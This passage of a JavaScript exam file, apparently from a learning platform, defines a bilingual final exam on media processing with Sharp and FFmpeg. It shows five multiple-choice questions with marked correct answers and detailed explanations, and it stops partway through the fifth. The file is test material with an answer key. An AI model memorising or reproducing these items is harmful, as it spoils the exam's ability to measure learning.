/**
 * Media Processing — Final Exam (FE): 50 câu trắc nghiệm phủ cả 11 chương
 * (s00–s10).
 *
 * Đề tự soạn, bám sát `content/courses/media-processing/s00…s10`. MỌI con số,
 * mọi đoạn output và mọi thông báo lỗi trong đề đều CHẠY THẬT trên:
 *
 *   sharp 0.35.4 · libvips 8.18.6 (aom 3.15.0, webp 1.6.0, heif 1.23.2,
 *   mozjpeg 0826579) · ffmpeg 8.1.2 / ffprobe 8.1.2 (Homebrew, libx264 +
 *   libsvtav1 + libopus + libmp3lame + videotoolbox) · Node v22.21.0 ·
 *   darwin-arm64 (macOS 26.6.2, 10 nhân, sharp.concurrency() = 8).
 *
 * File mẫu là file TỰ SINH, không phải ảnh/video của dự án: ảnh 4032×3024 dựng
 * bằng `mandelbrot` + `noise` của lavfi (7.857.079 B JPEG), bốn bản sao của nó
 * mang EXIF Orientation 1/3/6/8, một avatar PNG 400×400, một "quả bom" PNG một
 * màu 16000×16000 (776.180 B), một GIF động 48 frame 480×270 từ `testsrc`, một
 * clip 10 s 720p và một clip 3 phút 360p từ `testsrc2`, cùng vài file WAV/MP3 từ
 * `sine`. Không đụng `uploads/`, không đụng R2/CDN.
 *
 * ⚠️ BẢY CHỖ MÁY KHÁC GIÁO TRÌNH, đã đo lại và ĐỀ THEO MÁY:
 *
 *   • Bài 1.4 nói thứ tự `.resize()` ↔ `.rotate()` đổi kết quả: resize trước
 *     thì trần 1200 áp lên chiều rộng ĐÃ LƯU nên ảnh dọc ra 900×1200, rotate
 *     trước thì ra 1200×1600. Trên sharp 0.35.4 CẢ HAI THỨ TỰ đều ra
 *     **1200×1600** — `.rotate()` không tham số là một CỜ LÚC NẠP, không phải
 *     một bước trong chuỗi (`sharp(src, { autoOrient: true })` cho đúng kết quả
 *     đó). Nên đề chỉ hỏi "gọi `.rotate()` không tham số", KHÔNG hỏi con số phụ
 *     thuộc thứ tự.
 *
 *   • Bài 2.2 nói một ràng buộc `height` áp lên CẢ DẢI và "ép 48 frame vào một
 *     dải cao 270px". Đo thật: `resize({ width: 240, height: 135 })` giữ nguyên
 *     `pages=48, pageHeight=135`; còn `resize({ width: 240, height: 60 })` trả
 *     về **`pages=2`** — frame bị VỨT chứ không bị ép, vì `fit:'cover'` mặc định
 *     CẮT cái dải. Kết luận của bài (resize chỉ theo width) vẫn đúng; đề dùng cơ
 *     chế ĐO ĐƯỢC.
 *
 *   • Bài 7.2 nói bỏ `-hls_playlist_type vod` thì playlist thiếu
 *     `#EXT-X-ENDLIST` nên player coi file đã xong là luồng live. Trên ffmpeg
 *     8.1.2, **CẢ HAI** playlist đều kết thúc bằng `#EXT-X-ENDLIST`; khác biệt
 *     duy nhất là dòng `#EXT-X-PLAYLIST-TYPE:VOD` (và mặc định là
 *     `#EXT-X-VERSION:6`, không phải 3). Đề KHÔNG có câu nào dựa vào việc thiếu
 *     ENDLIST.
 *
 *   • Bài 4.2 trích thông báo lỗi của bug khoảng trắng là `Unable to find a
 *     suitable output format for ':measured_I=…'`. ffmpeg 8.1.2 in ra
 *     `Error initializing the muxer for :measured_I=…: Invalid argument` rồi
 *     `Error opening output file :measured_I=…`. Đề dùng nguyên văn của máy.
 *
 *   • Bài 1.2 liệt kê `pages: 1` trong kết quả `metadata()` và dạy tự đảo trục
 *     khi `orientation >= 5`. sharp 0.35.4 **không trả `pages`** cho một JPEG
 *     tĩnh, và thêm `mediaType`, `isPalette`, `resolutionUnit`, cùng
 *     **`autoOrient: { width, height }`** vốn đã là kích thước SAU xoay — nên
 *     hàm đảo trục viết tay không còn cần thiết.
 *
 *   • Bài 0.1 và 2.3 nói AVIF encode chậm hơn WebP khoảng 10–13×. Đo thật trên
 *     darwin-arm64 với libaom 3.15.0: AVIF q50 = 623 ms so với WebP q80 =
 *     193 ms, tức **3,2×**. Chiều thì đúng, độ lớn thì không — nên đề chỉ hỏi
 *     cái bẫy THANG QUALITY (tái hiện được: AVIF q80 = 527 KB so với WebP q80 =
 *     264 KB), không hỏi tỉ số tốc độ.
 *
 *   • Bài 3.3 có bảng preset với kích thước giảm đều từ `ultrafast` xuống
 *     `veryslow`. Đo thật trên clip 10 s 720p `testsrc2` ở crf 23: `veryfast`
 *     (3.045.931 B) ra **NHỎ HƠN** `faster`, `fast`, `medium` và `slow`. Chỉ
 *     THỜI GIAN encode là đơn điệu (228 → 1.316 ms). Đề chỉ hỏi thời gian và cơ
 *     chế, không hỏi thứ tự kích thước.
 *
 * ⚠️ NHỮNG CHỖ KHÔNG ĐO ĐƯỢC / SỐ ĐO KHÔNG ỔN ĐỊNH ⇒ ĐÃ TRÁNH RA ĐỀ:
 *   • Tỉ số 318× của `-ss` sau `-i`: máy này cho 59 ms vs 548 ms (9,3×) trên
 *     clip 3 phút 360p, và tỉ số đó tăng theo thời lượng lẫn độ phân giải. Đề
 *     hỏi CƠ CHẾ và trích đúng hai con số đã đo.
 *   • Bộ lọc `thumbnail=300`: 94 ms so với 69 ms của `-ss` thẳng trên clip tổng
 *     hợp — không tái hiện được khoảng cách 2,8 s vs 0,09 s của giáo trình.
 *   • "PNG thắng WebP trên ảnh chụp màn hình": trên file mẫu của tôi WebP ra
 *     86.714 B còn PNG 409.427 B. Không tái hiện được ⇒ không ra đề.
 *   • Mọi phép đo THỜI GIAN CHẠY SONG SONG (concurrency, p99 dưới tải): máy này
 *     đang có agent khác chạy, nên tôi KHÔNG đo song song lần nào.
 *   • Các dữ kiện phía trình duyệt và giá dịch vụ (Safari chỉ giải mã 4:2:0,
 *     hls.js, thuộc tính `<video>`, giá R2/S3, mốc LUFS của Spotify) là dữ kiện
 *     TRÍCH DẪN, không đo được ở đây — những câu chạm tới chúng đều hỏi cơ chế
 *     hoặc hỏi nửa đo được của vấn đề.
 *
 * Phân bố câu theo chương:
 *   s00 giới thiệu ................ 3   (q1–q3)
 *   s01 nền tảng Sharp ............ 8   (q4–q11)
 *   s02 Sharp trong production .... 6   (q12–q17)
 *   s03 FFmpeg từ Node ............ 7   (q18–q24)
 *   s04 âm thanh .................. 6   (q25–q30)
 *   s05 đường ống upload .......... 5   (q31–q35)
 *   s06 chi phí ................... 4   (q36–q39)
 *   s07 streaming ................. 4   (q40–q43)
 *   s08 live ...................... 3   (q44–q46)
 *   s09 chẩn đoán ................. 2   (q47–q48)
 *   s10 tổng kết .................. 2   (q49–q50)
 *
 * Phân bố vị trí đáp án (kiểm bằng lệnh dưới): A 12 · B 13 · C 13 · D 12.
 *   node -e "import('./content/exams/MEDIA-PROCESSING-FE.mjs').then(m=>{const d={};m.default.exams[0].questions.forEach(q=>q.correctIndexes.forEach(c=>d[c]=(d[c]||0)+1));console.log(d)})"
 *
 * Seed: node scripts/academy-seed-exam.mjs --file ./content/exams/MEDIA-PROCESSING-FE.mjs --apply
 */
import { B, EX, code, c, mcq } from './_lib/media-exam-kit.mjs';

const INSTRUCTIONS =
  '<div class="ml-en">' +
  '<p><b>Final Exam</b> — 50 multiple-choice questions across all eleven chapters, from "which format is right for this job" to "both real bugs in this course returned HTTP 200". Many questions show a real terminal transcript or a real measurement; every one of those came from actually running the command on sharp 0.35.4 / libvips 8.18.6 / ffmpeg 8.1.2, so read the transcript rather than the intuition.</p>' +
  '<p>Three habits pay off here. First, ask the file what it is: <code>metadata()</code> and <code>ffprobe</code> read a header in under a millisecond and settle most of these questions before any theorising. Second, separate the two budgets — bytes on the wire and pixels in RAM are different numbers, and only the second one predicts an out-of-memory. Third, remember that in media a green exit code proves almost nothing: the loudness bug, the lost GIF frames and the sideways photo all produced a structurally valid file and a successful return.</p>' +
  '<p>You can flag a question and come back to it. The timer auto-submits when it ends, and every question shows a bilingual explanation afterwards.</p>' +
  '</div>' +
  '<div class="ml-vi">' +
  '<p><b>Thi cuối khoá</b> — 50 câu trắc nghiệm phủ cả mười một chương, từ "format nào đúng cho việc này" tới "cả hai bug thật của khoá đều trả HTTP 200". Nhiều câu cho sẵn một đoạn terminal thật hoặc một con số đo thật; mọi thứ loại đó đều lấy từ việc chạy thật câu lệnh trên sharp 0.35.4 / libvips 8.18.6 / ffmpeg 8.1.2, nên hãy đọc đoạn terminal thay vì đoán theo cảm tính.</p>' +
  '<p>Ba thói quen giúp ích ở đây. Một, hãy HỎI FILE xem nó là cái gì: <code>metadata()</code> và <code>ffprobe</code> đọc header trong chưa tới một mili giây và giải quyết phần lớn những câu này trước khi bạn kịp suy luận. Hai, tách bạch hai ngân sách — byte trên dây và pixel trong RAM là hai con số khác nhau, và chỉ con số thứ hai mới dự báo được một cú tràn bộ nhớ. Ba, nhớ rằng trong media một mã thoát bằng 0 gần như không chứng minh được gì: bug độ to, những frame GIF bị mất và tấm ảnh nằm nghiêng đều sinh ra một file hợp lệ về cấu trúc và một lượt trả về thành công.</p>' +
  '<p>Bạn có thể đánh dấu câu để quay lại sau. Hết giờ hệ thống tự nộp, và sau khi nộp mỗi câu đều có lời giải thích song ngữ.</p>' +
  '</div>';

export default {
  course: { slug: 'media-processing' },
  exams: [
    {
      kind: 'FE',
      code: 'FE',
      source: 'SAMPLE',
      sortOrder: 4,
      title: B(
        'Final Exam — the whole Media Processing course (50 questions)',
        'Thi cuối khoá — toàn bộ khoá Media Processing (50 câu)',
      ),
      description: B(
        'Fifty multiple-choice questions covering all eleven chapters: which format fits which job and where the encoding should happen, Sharp\'s lazy pipeline and its pixel budget, EXIF rotation and resize fit modes, SVG as stored XSS and the animation frames you lose in silence, calling FFmpeg without a shell, seeking, transcoding and the flags that decide whether a file plays at all, audio through pipes and two-pass loudness, the single upload door and the keys it builds, what CPU actually costs, progressive versus HLS delivery, the three latency tiers of live media, and a method for diagnosing failures that return success.',
        'Năm mươi câu trắc nghiệm phủ cả mười một chương: format nào hợp việc nào và nên xử lý ở đâu, pipeline lười của Sharp và ngân sách pixel của nó, xoay EXIF và các fit mode của resize, SVG như một lỗ stored XSS và những frame ảnh động mất đi trong im lặng, gọi FFmpeg mà không qua shell, tua, transcode và những cờ quyết định file có phát được hay không, âm thanh chảy qua pipe và chuẩn hoá độ to hai lượt, một cửa upload duy nhất và những key nó dựng, CPU thực sự tốn bao nhiêu, phát progressive so với HLS, ba bậc độ trễ của media trực tiếp, và một phương pháp chẩn đoán những lỗi trả về thành công.',
      ),
      durationMinutes: 60,
      totalPoints: 10,
      passMark: 5,
      shuffleQuestions: true,
      shuffleOptions: false,
      isPublished: true,
      instructions: INSTRUCTIONS,
      questions: [

        /* ── Mục 0 — format, và xử lý ở đâu (3 câu) ──────────────────────── */

        // q1 · đáp án 0
        mcq({
          prompt: B(
            'A colleague says "we serve MP4, so we are not using HLS". What are the three separate concepts being conflated there?',
            'Một đồng nghiệp nói "bọn mình phục vụ MP4, nên không dùng HLS". Ba khái niệm riêng biệt nào đang bị gộp lại ở đó?',
          ),
          options: [
            B(
              'Container (MP4, WebM — the wrapper for tracks and metadata), codec (H.264, AV1 — how bytes are compressed), and delivery (one HTTP GET versus manifest plus segments). "MP4" names only the wrapper, not the codec or streaming protocol.',
              'Container (MP4, WebM — vỏ chứa track và metadata), codec (H.264, AV1 — cách nén dữ liệu) và cách phát (một lượt HTTP GET so với manifest kèm các segment). "MP4" chỉ gọi tên lớp vỏ, không nói lên codec hay giao thức phát.',
            ),
            B(
              'Resolution (720p, 1080p, 4K), frame rate (24, 30, 60 fps), and bit depth (8-bit, 10-bit). Those three parameters determine file size and bitrate, and picking MP4 versus HLS comes later because the format follows from the target resolution.',
              'Độ phân giải (720p, 1080p, 4K), tốc độ khung hình (24, 30, 60 fps) và độ sâu bit (8-bit, 10-bit). Ba tham số đó quyết định dung lượng và bitrate, còn chọn MP4 hay HLS nằm ở bước sau vì định dạng suy ra từ độ phân giải đích.',
            ),
            B(
              'File extension, MIME type, and magic bytes. All three label the same media file at three layers of the HTTP stack, and a mismatch between the URL extension and the server response header is what people mean by "MP4 versus HLS".',
              'Đuôi file, MIME type và magic byte. Cả ba đều gắn nhãn cùng một file media ở ba tầng của ngăn xếp HTTP, và sự lệch pha giữa đuôi URL với header phản hồi của máy chủ chính là ý nghĩa thực tế của câu "MP4 so với HLS".',
            ),
            B(
              'Upload-time processing, background processing, and on-demand processing. HLS belongs to the third category because playlists are generated only when the first viewer opens the video, while a plain MP4 is always encoded at upload time.',
              'Xử lý lúc upload, xử lý nền và xử lý theo yêu cầu. HLS thuộc nhóm thứ ba vì playlist chỉ được tạo ra khi người xem đầu tiên mở video, còn một file MP4 thông thường luôn được encode ngay trong lúc người dùng tải file lên.',
            ),
          ],
          correct: 0,
          explanation: EX(
            'The whole chapter rests on keeping these apart. A <b>container</b> is the wrapper — <code>.mp4</code>, <code>.webm</code>, <code>.mov</code> — holding one or more tracks plus an index. A <b>codec</b> is the compression of one track: H.264 (universal), H.265 (~50% smaller, patent-encumbered on the web), VP9 (no Safari), AV1 (royalty-free, slow encoder). A <b>delivery method</b> is how the browser fetches it: one Range-served HTTP GET, or a manifest plus segments (HLS, DASH). They are orthogonal — the exam ladder in Chapter 7 produces H.264 inside MPEG-TS segments described by an <code>.m3u8</code>, which is simultaneously "H.264", "not MP4" and "HLS". Option 2 lists real parameters but none of them is the container/codec/delivery split. Option 3 lists three ways of <em>identifying</em> a file, which is Chapter 9\'s diagnosis material, not this. Option 4 lists the three architectures from Lesson 0.2, which is about <em>when</em> the work runs, not about what the artifact is.',
            'Cả chương này dựa trên việc giữ ba thứ đó tách nhau. <b>CONTAINER</b> là cái vỏ — <code>.mp4</code>, <code>.webm</code>, <code>.mov</code> — chứa một hay nhiều track cộng một chỉ mục. <b>CODEC</b> là cách nén của một track: H.264 (phổ dụng), H.265 (nhỏ hơn ~50%, vướng bằng sáng chế trên web), VP9 (không có Safari), AV1 (miễn phí bản quyền, encoder chậm). <b>CÁCH PHÁT</b> là cách trình duyệt lấy nó về: một lượt HTTP GET phục vụ theo Range, hay một manifest cộng các segment (HLS, DASH). Ba thứ vuông góc nhau — bậc thang ở Chương 7 sinh ra H.264 nằm trong các segment MPEG-TS được mô tả bởi một file <code>.m3u8</code>, tức đồng thời là "H.264", "không phải MP4" và "HLS". Phương án 2 liệt kê những tham số có thật nhưng không cái nào là bộ ba container/codec/cách phát. Phương án 3 liệt kê ba cách NHẬN DẠNG một file, vốn là chất liệu chẩn đoán của Chương 9, không phải chuyện này. Phương án 4 liệt kê ba kiến trúc của Bài 0.2, vốn nói về việc chạy KHI NÀO, không nói hiện vật là cái gì.',
          ),
        }),

        // q2 · đáp án 2
        mcq({
          prompt: B(
            'A user posts a 60-second phone clip. Where should the transcode run, and what is the argument that settles it?',
            'Một người dùng đăng một clip điện thoại 60 giây. Việc transcode nên chạy ở đâu, và lập luận nào chốt được điều đó?',
          ),
          options: [
            B(
              'Upload-time inside the request handler, because returning a playable URL immediately guarantees consistent state and lets you skip tracking a processing status in the database.',
              'Ngay lúc upload trong request handler, vì trả về ngay một URL phát được sẽ bảo đảm trạng thái nhất quán và giúp bỏ hẳn trạng thái đang xử lý trong cơ sở dữ liệu.',
            ),
            B(
              'In the browser using WebCodecs, because the client already holds the raw video file and offloading the entire transcode to the user\'s phone removes server CPU cost and guarantees uniform H.264 output everywhere.',
              'Trong trình duyệt bằng WebCodecs, vì client đã giữ sẵn file video gốc và đẩy toàn bộ lượt transcode sang điện thoại người dùng sẽ xoá sạch chi phí CPU máy chủ lẫn bảo đảm output H.264 đồng nhất ở mọi nơi.',
            ),
            B(
              'In a background worker — save the raw file, return a pending status, and enqueue the transcode. A 60-second phone video takes seconds to tens of seconds of CPU and would stall an HTTP POST.',
              'Trong một worker nền — lưu file thô, trả ngay trạng thái chờ rồi đẩy vào hàng đợi. Một clip điện thoại 60 giây tốn vài giây đến hàng chục giây CPU và sẽ làm treo yêu cầu HTTP POST.',
            ),
            B(
              'On-demand behind a CDN, because most uploaded clips are never opened and transcoding lazily on the first viewer\'s request means you only pay CPU for watched clips, making it the cheapest choice with no upfront wait.',
              'Theo yêu cầu đằng sau CDN, vì đa số clip tải lên không ai mở xem và chỉ transcode lười ở lượt xem đầu tiên giúp bạn chỉ tốn CPU cho clip có người xem, nên đây là lựa chọn rẻ nhất mà không phải chờ lúc đăng.',
            ),
          ],
          correct: 2,
          explanation: EX(
            'Video is the one case with no judgment call in it. Measured on this machine, re-encoding a <em>10-second</em> 720p clip at <code>-preset medium</code> took 922 ms; a 60-second phone clip easily takes several seconds at 720p and tens of seconds at higher resolutions or heavier bitrates. Holding a request handler that long ties up a worker, and the browser shows a hung POST. So: write the raw bytes to storage, insert a row with a pending status, enqueue, and return. Option 1 is the classic trap — avoiding a processing state is not even a real saving because you still need FAILED and ORPHANED states anyway. Option 2 moves the cost to the client but gives up control over the output codec, profile, and pixel format, which is how Safari black-screen bugs reach production. Option 4 works for <em>images</em>, but on-demand video forces the first viewer to wait through the entire transcode with no cache to hide behind.',
            'Video là trường hợp duy nhất không cần phân vân. Đo trên máy này, encode lại một clip 720p dài <em>10 giây</em> ở <code>-preset medium</code> mất 922 ms; một clip điện thoại 60 giây dễ tốn khoảng 6 giây ở 720p và lên tới hàng chục giây ở độ phân giải hay bitrate cao hơn. Giữ một request handler lâu như vậy làm kẹt worker, còn trình duyệt thì thấy một lượt POST treo. Vì thế: ghi byte thô vào kho, chèn một dòng với trạng thái chờ, đẩy vào hàng đợi rồi trả về ngay. Phương án 1 là cái bẫy quen thuộc — né trạng thái đang xử lý cũng không tiết kiệm được bao nhiêu vì bạn vẫn cần các trạng thái FAILED và ORPHANED. Phương án 2 đẩy chi phí sang client nhưng đánh mất quyền kiểm soát codec, profile và pixel format đầu ra, mở đường cho bug màn hình đen trên Safari lọt vào production. Phương án 4 phù hợp với ẢNH, nhưng video theo yêu cầu bắt người xem đầu tiên chờ trọn lượt transcode mà không có lớp cache nào che chắn.',
          ),
        }),

        // q3 · đáp án 1
        mcq({
          prompt: B(
            'Two WAV files were generated from the same 5-second tone and measured on disk:' +
              code('tone-16k-mono-5s.wav      160,078 bytes\ntone-44k-stereo-5s.wav    882,078 bytes') +
              'What produces the 5.5× gap, and what does it tell you about a voice-note feature?',
            'Hai file WAV được sinh từ cùng một tiếng tone 5 giây và đo trên đĩa:' +
              code('tone-16k-mono-5s.wav      160.078 byte\ntone-44k-stereo-5s.wav    882.078 byte') +
              'Cái gì tạo ra khoảng cách 5,5×, và nó nói gì về một tính năng tin nhắn thoại?',
          ),
          options: [
            B(
              'The 44.1 kHz file uses a higher-precision encoder that keeps vocal detail the 16 kHz file discards. A voice note should therefore be recorded at 44.1 kHz stereo and downsampled only on playback once the client reports its speaker capabilities.',
              'File 44,1 kHz dùng một bộ encode độ chính xác cao hơn nên giữ được chi tiết giọng nói mà file 16 kHz bỏ đi. Vì vậy tin nhắn thoại nên thu ở 44,1 kHz stereo rồi chỉ hạ tần số lúc phát khi thiết bị báo cấu hình loa.',
            ),
            B(
              'Uncompressed PCM size is <code>sampleRate × bitDepth/8 × channels × seconds</code> (+78-byte WAV header): 160,000 vs 882,000 bytes. At 16 kHz mono, Nyquist reaches 8 kHz — enough for clear speech without paying 5.5× for stereo and music-grade bandwidth.',
              'Kích thước PCM chưa nén bằng <code>sampleRate × bitDepth/8 × channels × giây</code> (+78 byte header WAV): 160.000 so với 882.000 byte. Ở 16 kHz mono, Nyquist đạt 8 kHz — đủ rõ cho giọng nói mà không tốn gấp 5,5 lần cho stereo và dải tần mức nghe nhạc.',
            ),
            B(
              'WAV embeds a separate frequency lookup table for every audio channel, so adding a second channel doubles the file size on its own while sample rate supplies the remaining factor. Voice notes should stay mono, though any sample rate costs about the same.',
              'WAV nhúng một bảng tra tần số riêng cho từng kênh âm thanh, nên thêm kênh thứ hai tự nó đã làm file tăng gấp đôi còn tần số lấy mẫu góp phần hệ số còn lại. Tin nhắn thoại nên giữ mono, còn tần số lấy mẫu nào thì dung lượng cũng gần như nhau.',
            ),
            B(
              'The 5.5× difference comes from WAV chunk-header overhead, which grows rapidly with the number of sample blocks written. Converting to MP3 removes that container overhead completely, so you can store MP3 and ignore sample rate and channel count.',
              'Chênh lệch 5,5 lần đến từ phần phụ trội header của các chunk WAV, vốn tăng nhanh theo số khối mẫu được ghi. Đổi sang MP3 sẽ xoá sạch phần phụ trội container đó, nên chỉ cần lưu MP3 và không phải bận tâm tới tần số lấy mẫu hay số kênh.',
            ),
          ],
          correct: 1,
          explanation: EX(
            'Measured, and the formula predicts it to the byte: 16000 × 2 × 1 × 5 = 160,000 against a 160,078-byte file, and 44100 × 2 × 2 × 5 = 882,000 against 882,078 — the same 78-byte header in both. The same check on an 8-second source gave 256,078 / 512,078 / 705,678 / 1,411,278 bytes for the four rate-and-channel combinations, all matching. By Nyquist, a sample rate of <i>N</i> represents frequencies up to <i>N</i>/2, so 16 kHz covers up to 8 kHz. While high-frequency fricatives (like /s/ and /f/) do carry some energy above 8 kHz, core speech intelligibility lives well below 8 kHz, and a single-speaker voice note does not benefit from a second stereo channel — so paying 5.5× for 44.1 kHz stereo is wasted bandwidth and storage. Option 1 inverts the rule: upsampling invents no detail, and recording music-grade stereo just to downsample later wastes upload bytes. Option 3 invents a "frequency table"; PCM is a raw list of amplitude samples. Option 4 mistakes a 78-byte header for 722 KB of payload, and switching to a lossy codec moves the sizing decision to bitrate rather than eliminating it.',
            'Đo thật, và công thức dự báo đúng tới từng byte: 16000 × 2 × 1 × 5 = 160.000 so với file 160.078 byte, và 44100 × 2 × 2 × 5 = 882.000 so với 882.078 — cùng một header 78 byte ở cả hai. Phép kiểm tương tự trên nguồn 8 giây cho 256.078 / 512.078 / 705.678 / 1.411.278 byte cho bốn tổ hợp tần số và số kênh, đều khớp. Theo Nyquist, tần số lấy mẫu <i>N</i> biểu diễn được các tần số tới <i>N</i>/2, nên 16 kHz bao tới 8 kHz. Dù một số âm xát (như /s/, /f/) vẫn có năng lượng trên 8 kHz, phần lớn độ rõ lời của tiếng nói tập trung dưới 8 kHz và một tin nhắn thoại một người nói không cần thêm kênh stereo — vì vậy trả gấp 5,5 lần dung lượng cho 44,1 kHz stereo là lãng phí. Phương án 1 đảo ngược quy tắc: lấy mẫu cao hơn rồi hạ xuống sau chỉ tốn thêm băng thông tải lên mà không tạo thêm chi tiết hữu ích. Phương án 3 bịa ra "bảng tần số"; PCM đơn thuần là chuỗi các mẫu biên độ. Phương án 4 nhầm header 78 byte với 722 KB dữ liệu, và chuyển sang MP3 chỉ dời quyết định dung lượng sang mức bitrate chứ không xoá bỏ nó.',
          ),
        }),

        /* ── Chương 1 — nền tảng Sharp (8 câu) ───────────────────────────── */

        // q4 · đáp án 3
        mcq({
          prompt: B(
            'A script printed RSS around a Sharp pipeline on a 7.86 MB, 4032×3024 JPEG:' +
              code("trước            88 MB\nsau khi chain    88 MB\nsau toBuffer     113 MB   output 264 KB") +
              'What does the flat middle line prove?',
            'Một script in RSS quanh một chuỗi Sharp trên ảnh JPEG 7,86 MB, 4032×3024:' +
              code("trước            88 MB\nsau khi chain    88 MB\nsau toBuffer     113 MB   output 264 KB") +
              'Dòng giữa không đổi chứng minh điều gì?',
          ),
          options: [
            B(
              'That libvips decoded the JPEG into an external shared memory pool invisible to <code>process.memoryUsage().rss</code>, so RSS only rises at the end when the encoded output buffer is copied back into the V8 heap.',
              'Rằng libvips đã giải mã ảnh JPEG vào một vùng nhớ dùng chung nằm ngoài tầm nhìn của <code>process.memoryUsage().rss</code>, nên RSS chỉ tăng ở bước cuối khi buffer đã encode được chép ngược về heap của V8.',
            ),
            B(
              'That the resize step was skipped because the input was already within target bounds, so no pixel buffer was allocated until final WebP encoding.',
              'Rằng bước resize bị bỏ qua vì đầu vào đã nằm trong ngưỡng đích, nên chưa có vùng đệm pixel nào được cấp phát trước khi encode WebP ở cuối.',
            ),
            B(
              'That baseline JPEG decoding is lazy per scan line and holds no memory until the final scan is requested, whereas a progressive JPEG would have caused the 25 MB RSS jump immediately on the chain line.',
              'Rằng bộ giải mã JPEG baseline lười theo từng dòng quét và chưa chiếm bộ nhớ cho tới khi scan cuối được gọi, trong khi một ảnh JPEG progressive sẽ gây ra cú nhảy 25 MB RSS ngay tại dòng nối chuỗi.',
            ),
            B(
              'That <code>.resize().rotate().webp()</code> only queued instructions without decoding. All decoding, transforms, and encoding run inside <code>toBuffer()</code>, where +25 MB and errors occur.',
              'Rằng <code>.resize().rotate().webp()</code> chỉ xếp hàng chỉ thị mà chưa giải mã. Mọi bước giải mã, biến đổi và encode đều chạy trong <code>toBuffer()</code>, nơi phát sinh +25 MB và lỗi.',
            ),
          ],
          correct: 3,
          explanation: EX(
            'Sharp\'s transform methods return <code>this</code> and append to an instruction list; nothing is decoded until an output call. The measurement shows it directly — building the chain moved RSS by 0 MB, and <code>toBuffer()</code> moved it by 25 MB while producing a 264 KB file. Three practical consequences follow, and all three are exam material: errors surface at the <code>await</code>, not at <code>.resize()</code>; a pipeline that has produced output is not safe to reuse, so <code>clone()</code> is the tool for many variants; and the memory that matters is <code>width × height × channels</code> at output time, which is what a concurrency gate is sized against. Option 1 is wrong on the mechanism — libvips allocations are ordinary process memory and RSS does see them, which is exactly why the third line moves. Option 2 is false here: the source is 4032 px wide against a 1200 px target, so the resize very much ran. Option 3 invents per-scan laziness; libvips streams in horizontal strips, but that streaming happens <em>during</em> <code>toBuffer()</code>, not before it.',
            'Các method biến đổi của Sharp trả về <code>this</code> và nối thêm vào một danh sách chỉ thị; không gì được giải mã cho tới một lời gọi output. Phép đo cho thấy điều đó trực tiếp — dựng chuỗi làm RSS đổi 0 MB, còn <code>toBuffer()</code> làm nó đổi 25 MB trong khi sinh ra một file 264 KB. Ba hệ quả thực dụng theo sau, và cả ba đều là chất liệu ra đề: lỗi hiện ra ở cái <code>await</code>, không phải ở <code>.resize()</code>; một pipeline đã sinh output thì không an toàn để tái dùng, nên <code>clone()</code> là công cụ cho nhiều variant; và phần bộ nhớ đáng kể là <code>width × height × channel</code> ở thời điểm output, đó chính là cái mà một cổng concurrency phải cân theo. Phương án 1 sai ở cơ chế — cấp phát của libvips là bộ nhớ tiến trình bình thường và RSS có thấy chúng, đó đúng là lý do dòng thứ ba nhúc nhích. Phương án 2 sai ở đây: nguồn rộng 4032 px so với đích 1200 px, nên bước resize chắc chắn đã chạy. Phương án 3 bịa ra sự lười theo từng scan; libvips có chảy dòng theo dải ngang, nhưng việc chảy đó diễn ra TRONG <code>toBuffer()</code>, không phải trước nó.',
          ),
        }),

        // q5 · đáp án 1
        mcq({
          prompt: B(
            'This code never enters the <code>catch</code>, even for a buffer that is not an image:' +
              code("let p\ntry {\n  p = sharp(buf).resize(800).webp()\n} catch (err) {\n  return res.status(400).json({ error: err.message })\n}\nconst out = await p.toBuffer()") +
              'Why, and what does the real error say?',
            'Đoạn mã này không bao giờ vào <code>catch</code>, kể cả với một buffer không phải ảnh:' +
              code("let p\ntry {\n  p = sharp(buf).resize(800).webp()\n} catch (err) {\n  return res.status(400).json({ error: err.message })\n}\nconst out = await p.toBuffer()") +
              'Vì sao, và lỗi thật nói gì?',
          ),
          options: [
            B(
              'Sharp validates asynchronously in a worker thread, so the rejection arrives on the next tick where a synchronous <code>try</code> cannot see it; the fix is a <code>process.on(\'unhandledRejection\')</code> handler that returns HTTP 400.',
              'Sharp kiểm tra bất đồng bộ trong một worker thread, nên lời từ chối tới ở tick sau mà khối <code>try</code> đồng bộ không thấy được; cách vá là gắn handler <code>process.on(\'unhandledRejection\')</code> để trả mã HTTP 400.',
            ),
            B(
              'The chain only queues instructions without inspecting the buffer, so the rejection happens at <code>await p.toBuffer()</code> with <code>Input buffer contains unsupported image format</code>. Wrap the <code>await</code>, not the chain.',
              'Chuỗi chỉ xếp hàng chỉ thị mà chưa kiểm buffer, nên lỗi chỉ ném ở <code>await p.toBuffer()</code> với <code>Input buffer contains unsupported image format</code>. Hãy bọc <code>await</code>, không phải chuỗi.',
            ),
            B(
              'The constructor catches decode errors internally and substitutes a 1×1 transparent placeholder so pipelines never fail mid-request; that placeholder reaches <code>toBuffer()</code>, which is why no error is thrown anywhere.',
              'Constructor tự bắt lỗi giải mã bên trong rồi thay bằng một ảnh 1×1 trong suốt để pipeline không gãy giữa request; chính ảnh giữ chỗ đó đi vào <code>toBuffer()</code>, nên chẳng có lỗi nào được ném ra ở đâu cả.',
            ),
            B(
              'Calling <code>webp()</code> resets the validation error recorded by <code>resize()</code> because format methods rebuild the instruction list; putting <code>webp()</code> first makes <code>catch</code> fire.',
              'Gọi <code>webp()</code> xoá trạng thái lỗi từ <code>resize()</code> vì method định dạng dựng lại danh sách chỉ thị; đặt <code>webp()</code> lên trước sẽ làm <code>catch</code> chạy.',
            ),
          ],
          correct: 1,
          explanation: EX(
            'Same mechanism as the previous question, seen from the error side. The constructor stores the buffer and the chain stores instructions; neither reads a byte of image data, so neither can know the buffer is garbage. Measured on sharp 0.35.4, the rejection message is exactly <code>Input buffer contains unsupported image format</code>, and it arrives from <code>toBuffer()</code>. The rule is one line long: wrap the <code>await</code>. In the repo\'s optimizer that is why there are exactly two <code>try</code> blocks, around <code>await pipeline.metadata()</code> and around <code>await pipeline.webp(...).toBuffer()</code> — the only two places libvips can fail. Option 1 describes a real hazard for genuinely fire-and-forget promises, but here the promise <em>is</em> awaited, so a <code>try</code> around that await catches it normally. Options 3 and 4 invent behaviour: there is no placeholder substitution, and <code>webp()</code> appends to the instruction list rather than rebuilding it.',
